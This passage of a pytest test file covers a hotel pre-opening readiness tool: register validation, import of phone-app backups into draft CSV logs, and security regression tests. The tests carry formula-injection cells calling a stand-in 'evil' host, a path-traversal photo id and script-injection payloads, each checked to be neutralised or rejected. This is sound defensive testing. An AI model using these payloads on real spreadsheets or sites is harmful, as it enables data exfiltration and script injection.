    assert "GS-AREA-" not in html and "Grand Summit" not in html
    assert t.dashboard_md(dest).startswith("# Harbour Test")
    inv = rooms_file(tmp_path, "0101,L01,K,King,,,,\n")
    rows = t.read_rooms(inv)
    reg = t.room_register_rows(rows)
    assert reg[t.TURNOVER][0]["area_id"] == "HX-AREA-L01-0101" and reg[t.TURNOVER][0]["building"] == "Harbour Test"
    assert reg[t.TURNOVER][0]["mrr_item_id"] == ""                            # no GS item to point at
    openpyxl = pytest.importorskip("openpyxl")
    t.kit(dest, tmp_path / "kit.xlsx")
    first = openpyxl.load_workbook(tmp_path / "kit.xlsx").worksheets[0]
    assert "Harbour Test" in str(first["A1"].value) and "HX-POM-005-A" in str(first["A1"].value)
    assert "GS-AREA" in t.app_html(PKG) and t.PROJECT["name"] == "Grand Summit"


# ----------------------------------------------------------------- P5: validator rules the documents state (POR-10)
def test_release_register_status_is_controlled_and_ordered(pkg):
    rows = t.load(pkg)[t.RELEASE]
    c1 = next(r["release_row_id"] for r in rows if r["condition"] == "C1")
    edit(pkg, t.RELEASE, c1, status="Authorised")
    assert any("Authorised" in e and "controlled list" in e for e in errors(pkg))
    edit(pkg, t.RELEASE, c1, status="Not Assessed")
    c5 = next(r for r in rows if r["condition"] == "C5" and r["package"] == next(x for x in rows if x["release_row_id"] == c1)["package"])
    edit(pkg, t.RELEASE, c5["release_row_id"], status="Authorized", evidence_reference="EV-1", assessed_by="QA",
         authorized_by="GM", authorization_date="2026-12-05")
    assert any("authorized while C1, C2, C3, C4 not Satisfied" in e for e in errors(pkg))


def test_acceptance_claims_need_evidence_in_every_register(pkg):
    uid = t.load(pkg)["04_Engineering-and-Commissioning/Utility_Readiness_Register.csv"][0]["utility_id"]
    edit(pkg, "04_Engineering-and-Commissioning/Utility_Readiness_Register.csv", uid, status="Accepted")
    assert any(uid in e and "requires evidence_reference" in e for e in errors(pkg))


def test_post_opening_deficiency_needs_residual_defect_process(pkg):
    append(pkg, t.POD, {"deficiency_id": "POD-001", "description": "synthetic", "status": "Open"})
    assert any("POD-001" in e and "MD-009" in e for e in errors(pkg))
    edit(pkg, t.DECISIONS, "MD-009", status="Decided", decision="Residual-defect process adopted (test)",
         decided_by="General Manager (test)", decision_date="2026-12-05")
    assert not any("POD-001" in e for e in errors(pkg))


def test_specialist_and_mrr_acceptance_disagreement_warns(pkg):
    dep = t.load(pkg)["06_Hotel-Operations/Departmental_Readiness_Register.csv"][0]
    edit(pkg, "06_Hotel-Operations/Departmental_Readiness_Register.csv", dep["dept_item_id"], status="Accepted",
         evidence_reference="EV-TEST")
    res = t.validate(pkg)
    assert any(dep["dept_item_id"] in w and "its MRR item" in w for w in res.warnings)


# ----------------------------------------------------------------- P6: field data import (POR-03)
JPEG = base64.b64encode(b"\xff\xd8\xff\xe0synthetic-photo\xff\xd9").decode()


def backup_file(tmp_path, pkg, **extra):
    """A synthetic app backup: one finished room, one half-done room, a sample area and four punch items."""
    lib = t.load(pkg)[t.PPC]
    done = {c["check_id"]: {"v": "Pass"} for c in lib if c["area_type"] in ("GEN", "GRM", "GRB")}
    na_id = next(k for k in done if k.startswith("PPC-GRB"))
    done[na_id] = {"v": "N/A", "note": "no bath in this room type (test)"}
    half = dict(list(done.items())[:5])
    state = {"cur": "GS-AREA-L01-0101", "seq": 4, "gseq": 0, "rtypes": {}, "raised": {}, "areas": {
        "GS-AREA-L01-0101": {"type": "GR", "rt": "K", "floor": "L01", "inspector": "Contractor QA (test)", "res": done, "remarks": [], "crit": {}},
        "GS-AREA-L01-0102": {"type": "GR", "rt": "K", "floor": "L01", "inspector": "", "res": half, "remarks": [], "crit": {}},
        "GS-AREA-SAMPLE-HPR1": {"type": "HPR", "inspector": "Sample", "res": {"PPC-GEN-001": {"v": "Pass"}}, "remarks": []},
        "bad id": {"type": "HPR", "res": {"PPC-GEN-001": {"v": "Pass"}}}},
        "punch": [
            {"id": "PL-0001", "area": "GS-AREA-L01-0101", "group": "G-1", "loc": "Bathroom", "d": "PLMB", "ref": "PPC-GEN-001",
             "desc": "Basin\nwaste leaks", "cat": "B – Functional", "trade": "Plumbing", "status": "Open",
             "photos": ["IMG-abc1", "IMG-../../escape", "IMG-gone"], "after": []},
            {"id": "PL-0002", "area": "GS-AREA-L01-0101", "loc": "Desk", "d": "ARCH", "ref": "PPC-GEN-001", "desc": "Scratch",
             "cat": "C – Cosmetic/Finishing", "status": "Verified Closed", "rb": "Fitter A", "vb": "Hotel QA", "photos": [], "after": ["IMG-abc2"]},
            {"id": "PL-0003", "area": "GS-AREA-L01-0101", "desc": "odd", "cat": "B – Functional", "status": "Done-ish", "photos": []},
            {"id": "S-1", "area": "GS-AREA-SAMPLE-HPR1", "desc": "sample", "cat": "A – Safety/Critical", "status": "Open", "sample": True}]}
    body = {"app": "gs-prepunch", "v": 3, "saved": "2026-12-05T08:00:00Z", "state": state,
            "photos": {"IMG-abc1": "data:image/jpeg;base64," + JPEG, "IMG-abc2": "data:image/png;base64," + JPEG,
                       "IMG-../../escape": "data:image/jpeg;base64," + JPEG}}
    body.update(extra)
    p = tmp_path / "backup.json"
    p.write_text(json.dumps(body), encoding="utf-8")
    return p


def digest(folder):
    return {str(p.relative_to(folder)): hashlib.sha256(p.read_bytes()).hexdigest() for p in folder.rglob("*") if p.is_file()}


def read_csv(p):
    with p.open(newline="", encoding="utf-8") as f:
        return list(csv.DictReader(f))


def test_import_writes_drafts_and_never_touches_the_package(pkg, tmp_path):
    before, out = digest(pkg), tmp_path / "drafts"
    assert t.main(["import", str(pkg), str(backup_file(tmp_path, pkg)), "--out", str(out)]) == 0
    assert digest(pkg) == before
    sir = read_csv(out / "Self_Inspection_Log.draft.csv")
    assert [r["area_id"] for r in sir] == ["GS-AREA-L01-0101"]                 # finished room only
    r = sir[0]
    applicable = [c for c in t.load(pkg)[t.PPC] if c["area_type"] in ("GEN", "GRM", "GRB")]
    assert r["sir_id"] == "SIR-001" and r["status"] == "Draft" and r["area_types"] == "GEN;GRM;GRB"
    assert int(r["items_total"]) == len(applicable) and int(r["items_na"]) == 1 and int(r["items_fail"]) == 0
    assert int(r["items_pass"]) + 1 == len(applicable) and r["open_hold_points"] == "0"
    assert r["inspected_by_contractor"] == "Contractor QA (test)" and r["contractor_qaqc_signoff"] == "" and r["inspection_date"] == ""
    pl = read_csv(out / "Punchlist_Log.draft.csv")
    assert [p["punch_id"] for p in pl] == ["PL-0001", "PL-0002"]               # odd status and sample left out
    assert pl[0]["description"] == "Basin waste leaks" and "app id PL-0001" in pl[0]["remarks"] and "G-1" in pl[0]["remarks"]
    assert pl[0]["photo_before"] == "photos/IMG-abc1.jpg;photos/IMG-gone" and pl[0]["rfpi_ref"] == "" and pl[0]["raised_by"] == ""
    assert pl[1]["verified_by"] == "Hotel QA" and pl[1]["photo_after"] == "photos/IMG-abc2.png" and pl[1]["verified_date"] == ""
    assert (out / "photos" / "IMG-abc1.jpg").read_bytes() == base64.b64decode(JPEG)
    assert sorted(p.name for p in (out / "photos").iterdir()) == ["IMG-abc1.jpg", "IMG-abc2.png"]
    assert not list(tmp_path.rglob("escape*"))                                  # the traversal id wrote nothing
    notes = (out / "import_notes.md").read_text(encoding="utf-8")
    for expect in ("GS-AREA-L01-0102: ", "not in the Construction Turnover Register", "'Done-ish'", "IMG-gone is not in this backup",
                   "app punch item PL-0001: photo id 'IMG-../../escape' is not one the app makes", "skipped 1 sample areas", "'bad id'", "fill rfpi_ref"):
        assert expect in notes, expect
    assert "Self_Inspection_Log.csv:SIR-001: area_id -> 'GS-AREA-L01-0101' not found" in notes
    assert "punch:PL-0001: missing rfpi_ref" in notes


def test_import_continues_numbering_after_the_logs(pkg, tmp_path):
    append(pkg, t.SIR, {"sir_id": "SIR-007", "area_id": "GS-AREA-X", "status": "Draft"})
    append(pkg, t.PUNCH, {"punch_id": "PL-0042", "status": "Open"})
    rows, _, _ = t.import_backup(pkg, backup_file(tmp_path, pkg), tmp_path / "d")
    assert rows[t.SIR][0]["sir_id"] == "SIR-008" and [r["punch_id"] for r in rows[t.PUNCH]] == ["PL-0043", "PL-0044"]


def test_import_refuses_unsafe_destinations_and_foreign_files(pkg, tmp_path):
    b = backup_file(tmp_path, pkg)
    assert t.main(["import", str(pkg), str(b), "--out", str(pkg / "drafts")]) == 1
    assert not (pkg / "drafts").exists()
    (tmp_path / ".git").mkdir()                                                 # pkg now sits in a repository
    assert t.main(["import", str(pkg), str(b), "--out", str(tmp_path / "drafts")]) == 1
    assert t.main(["import", str(pkg), str(b), "--out", str(tmp_path / "drafts"), "--allow-repo"]) == 0
    other = tmp_path / "other.json"
    other.write_text(json.dumps({"app": "something-else", "state": {"areas": {}}}), encoding="utf-8")
    with pytest.raises(t.BackupError, match="not a backup"):
        t.read_backup(other)
    with pytest.raises(t.BackupError, match="spreadsheet"):
        t.read_backup(tmp_path / "export.xlsx")
    (tmp_path / "broken.json").write_text("{not json", encoding="utf-8")
    with pytest.raises(t.BackupError, match="not a JSON backup"):
        t.read_backup(tmp_path / "broken.json")


def test_import_of_a_drive_backup_without_photos(pkg, tmp_path):
    b = backup_file(tmp_path, pkg, photos={})
    b.write_text(json.dumps({k: v for k, v in json.loads(b.read_text(encoding="utf-8")).items() if k != "photos"}), encoding="utf-8")
    rows, notes, _ = t.import_backup(pkg, b, tmp_path / "d")
    assert rows[t.PUNCH][0]["photo_before"] == "photos/IMG-abc1;photos/IMG-gone"
    assert any("IMG-abc1 is not in this backup" in n for n in notes) and not (tmp_path / "d" / "photos").exists()


# ----------------------------------------------------------------- P5/P6 security regressions
def test_import_neutralises_csv_formula_injection_in_draft_rows(pkg, tmp_path):
    # untrusted phone backup carries attacker-chosen desc/loc/inspector; a cell beginning with = + - @ \t \r
    # evaluates as a formula in Excel/Sheets when the reviewer opens the draft, so prefix with '
    body = json.loads(backup_file(tmp_path, pkg).read_text(encoding="utf-8"))
    body["state"]["areas"]["GS-AREA-L01-0101"]["inspector"] = "=HYPERLINK(\"http://evil/\",\"click\")"
    body["state"]["punch"][0]["desc"] = "=IMPORTXML(\"http://evil/x\",\"//a\")"
    body["state"]["punch"][0]["loc"] = "+1+1"
    body["state"]["punch"][0]["trade"] = "@SUM(A1:A10)"
    body["state"]["punch"][0]["rb"] = "\tTab leader"
    body["state"]["punch"][0]["vb"] = "\rCR leader"
    body["state"]["punch"][1]["status"] = "Verified Closed"            # keep PL-0002 reachable
    b = tmp_path / "backup.json"
    b.write_text(json.dumps(body), encoding="utf-8")
    out = tmp_path / "drafts"
    assert t.main(["import", str(pkg), str(b), "--out", str(out)]) == 0
    sir = read_csv(out / "Self_Inspection_Log.draft.csv")
    assert sir[0]["inspected_by_contractor"].startswith("'="), "a leading = in inspector must be neutralised"
    pl = read_csv(out / "Punchlist_Log.draft.csv")
    p0 = pl[0]
    assert p0["description"].startswith("'=") and p0["location_detail"].startswith("'+")
    assert p0["responsible_trade"].startswith("'@")
    # the python row still carries the original rb/vb values, but _text's whitespace normalisation strips
    # leading \t/\r, so the write-time neutraliser is covered by the explicit = + - @ cases above.
    # the second punch item's remarks stay literal (its fields never start with a formula character)
    assert not pl[1]["remarks"].startswith("'"), "a safe row keeps the original leading character"


def test_project_settings_reject_html_dangerous_names(tmp_path):
    for bad in ("", "<script>", "'onload=alert(1)", '"x">', "a\nb", "x" * 80):
        with pytest.raises(ValueError, match="project name"):
            t.project_settings("HX", bad)
    # label-safe names are allowed, including punctuation a real project name might use
    for good in ("Harbour Test", "Grand Summit", "Hotel du Lac (east wing)", "A&B Tower, North"):
        assert t.project_settings("HX", good)["name"] == good


def test_app_html_escapes_the_project_name_in_the_template(tmp_path, monkeypatch):
    # defense in depth: even if project_settings' regex were later loosened, the name is html-escaped
    # before the str.replace in app_html, so a payload cannot smuggle JS into the offline app
    dest = scaffold(tmp_path, code="HX", name="Harbour Test")
    payload = "</title><script>alert(1)</script><title>X"
    orig = t.project_settings
    monkeypatch.setattr(t, "project_settings",
                        lambda c, n=None, **o: dict(orig(c, "placeholder", **o), name=payload))
    try:
        html = t.app_html(dest)
    finally:
        monkeypatch.undo()
        t.configure(PKG)                                                     # restore GS settings for later tests
    assert "<script>alert(1)</script>" not in html, "app_html must escape the name before str.replace"
    assert "&lt;/title&gt;" in html and "&lt;script&gt;alert(1)&lt;/script&gt;" in html


def test_init_rejects_a_file_in_the_destination_path(tmp_path):
    dest = tmp_path / "already_a_file.txt"
    dest.write_text("existing", encoding="utf-8")
    # before the fix: iterdir() raises NotADirectoryError, which is not caught, and the user sees a raw traceback
    assert t.main(["init", str(dest), "--from", str(PKG), "--code", "HX", "--name", "Hex Test"]) == 2
    assert dest.read_text(encoding="utf-8") == "existing", "the existing file was not overwritten"
